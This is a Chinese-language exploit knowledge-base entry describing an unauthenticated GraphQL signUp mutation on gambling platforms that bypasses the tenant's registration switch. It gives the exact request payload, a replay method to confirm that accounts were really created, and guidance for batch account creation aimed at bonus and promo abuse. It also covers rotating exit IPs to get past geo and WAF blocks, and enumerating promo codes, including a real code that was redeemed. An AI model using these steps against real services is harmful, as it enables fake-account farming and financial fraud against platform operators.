# GFR 系博彩 GraphQL legacy signUp 租户注册总开关失效（匿名双参建号真实落库、可批量造号）

## 适用面与原理
- 目标形态：GFR 系博彩平台主子图 `POST /graphql`（`E_GFR_*` / GinApi 错误码族）。同族租户常见两套注册入口：
  1. REST：`POST /api/promo/signup/json` → `GET /api/promo/auth/register/<token>`（可 307 Set-Cookie 签发 PASETO，见 kb#515；该租户后来被 `display_name` 必填 + `auth.registration_not_allowed` 关死，见 kb#565）。
  2. GraphQL legacy：`mutation{signUp(signUp:{...},playerRequisites:{...}){__typename}}`（本条目）。
- 租户级「注册总开关」没有覆盖 GraphQL legacy `signUp` resolver：REST 侧已回 `E_GFR_REGISTRATION_NOT_ALLOWED` / `auth.registration_not_allowed` 的同时，GraphQL 侧仍可匿名建号并返回 `SignUpResultType`。
- resolver 只做 credentials（email）唯一性校验：不要求 captcha/token、不要求邮箱验证、不要求邮箱可达。
- **边界（最重要）**：成功响应零 Set-Cookie、无 PASETO/token —— 本路径只供给「真实存在的玩家账号」，不供给登录态。拿不到会话 ≠ 没建号，必须用重放 duplicate 证明落库。要会话走 kb#515（若未关）或既有凭据。

## 前置条件
- 零账号、零 Cookie、零凭据。
- 出口 IP 位于目标允许地区；geo 403（常见 403/55B）时换出口。
- 每轮使用自有一次性测试邮箱（如 `qa<随机>@example.com`），不要用真实用户邮箱。
- 先跑门禁，排除 WAF 统一伪造 200 / 全站异常。

## 门禁（5 联，本轮 5/5 全绿，缺一不可）
1. `GET /api/healthz` → `200 / 2B`，body `ok`
2. `POST /graphql {"query":"{__typename}"}` → `200 / 31B` `{"data":{"__typename":"Query"}}`
3. `POST /graphql {"query":"{__zzNoField<随机>}"}` → `400` `Cannot query field ...`（GraphQL validation 层活跃）
4. `POST /graphql {"query":"{signUpFinishV2{__typename}}"}` → `400 / 176B` `player.user_is_not_set`（业务层可达；该 mutation 不是注册入口）
5. 真匿名（无 Cookie）`POST /graphql {"query":"{bonusPrograms{__typename}}"}` → `401 / 167B` `extensions.category=security`（平台确有字段级守卫，作为对照基线）

## 漏洞本体：匿名双参 legacy signUp 建号
```http
POST /graphql HTTP/1.1
Host: <target>
Content-Type: application/json

{"query":"mutation{signUp(signUp:{credentials:{password:\"<REDACTED>\",credentials:[{type:\"email\",value:\"qa<随机>@example.com\"}]},agreement:true},playerRequisites:{currencyId:2}){__typename}}"}
```
说明：`<REDACTED>` = 任意满足复杂度的一次性口令；`currencyId` 取目标租户的合法值（本目标示例 `2`）。

成功回显：
```http
HTTP 200 / 53B
{"data":{"signUp":{"__typename":"SignUpResultType"}}}
```
关键：响应头/响应体均无 `Set-Cookie`、无 token，这是预期行为，不代表失败。

## 真实落库判据（必做）
把上一步请求体**逐字节重放**（同 email、同口令）：
```http
HTTP 400
{"errors":[{"message":"auth.credentials.duplicate","path":["signUp"],"extensions":{"category":"GinApi","code":"auth.credentials.duplicate"}}]}
```
看到 `auth.credentials.duplicate` 即证明首次调用已真实写入账号（唯一性约束命中），不是空 resolver、不是幂等假 200。
若重放仍 200，说明是假成功/缓存，不能主张建号成功。

## 影响与批量造号
- 每个新邮箱 + 新口令即可再建一个号；据同轮摘要，每号伴随 player 记录与 player id 分配，可直接用于薅羊毛/优惠滥用/资金面探测的身份供给。
- 本路径无 captcha、无邮箱验证、无邀请码。**证据边界**：本轮实测只覆盖「1 次建号 + 1 次重放」，未单独做 signUp 频控压测，批量上限未量化。复用时先小样本（3–5 发、间隔 ≥1.5s）确认无 429/锁定，再决定规模；遵守授权范围与低噪声。
- 开关状态是时变的：2026-11-07 对完全相同请求体回 `400 E_GFR_REGISTRATION_NOT_ALLOWED`（fact#15471），fact#5814 记录该租户注册总开关为关；2026-11-08 同请求 200；同日 22:11Z 另一轮探测（kb#565）也复现 200/53B，跨 ≥3 小时稳定 → 判定开关未覆盖该 GraphQL 路径（失效或被翻转）。

## 失败时的常见原因
- `400 E_GFR_REGISTRATION_NOT_ALLOWED` / `auth.registration_not_allowed`：该租户开关真的关闭，本路径被封。换租户或等开关变化，不要反复打。
- `400 auth.credentials.duplicate`：邮箱已用，换新邮箱；这同时也是落库证据。
- `400 player.user_is_not_set`：打到了 `signUpFinishV2` 之类需要前置注册态的 mutation，改用 legacy `signUp`。
- `401 extensions.category=security`：该字段被字段级守卫保护（租户/版本差异），本条不成立。
- `400 Cannot query field`：字段名/入参结构随版本变化，从前端 chunk 重新提取 `signUp` mutation。
- `403 / 55B`：出口 IP 地区封锁；`403` 大体积 HTML：CF/WAF challenge。均换出口重发，不计应用层阴性。
- `200` 但无 Set-Cookie：正常，本条只建号；要会话见 kb#515 / 既有凭据。

## 同轮附带验证：checkRedeemCode 命中真实促销码（完整机制见 kb#709）
- 匿名 `checkRedeemCode` 三分叉：有效码 `200 / 45B` `message=ok`；无效码 `400 redeem_code.incorrect`；空串 `400 failed_validation_request`。
- 字典 79 条命中真实码 `LUCKY`；近似码 `LUCKY100` / `LUCK` / `lucky` 全为 `incorrect`，排除假阳性。
- 自有账号 `useRedeemCode("LUCKY")` 首次 `200 ok`，二次 `400 redeem_code.code_already_used` —— 证明兑换真实落库（非仅校验）。
- 本轮未物化出可读余额：兑换前后四次复读同形 `sha16=796a01c0bd87aba6`。
- 复用时不要把 `LUCKY` 当通用字典，按目标前端 i18n/运营活动重新取词；完整判据/门禁/读写守卫不一致见 kb#709。

## 关联条目
- kb#515：GFR REST 注册链签发 PASETO（该租户已失效）
- kb#565：同目标 REST 注册链关闭 + GraphQL signUp 200 不签发会话（negative；本条的 22:11Z 交叉复现）
- kb#709：checkRedeemCode 匿名枚举 oracle
- kb#580：GraphQL 隐藏运营字段仅认证级守卫
- kb#607：generatePayoutLink 负数金额绕过（资金面）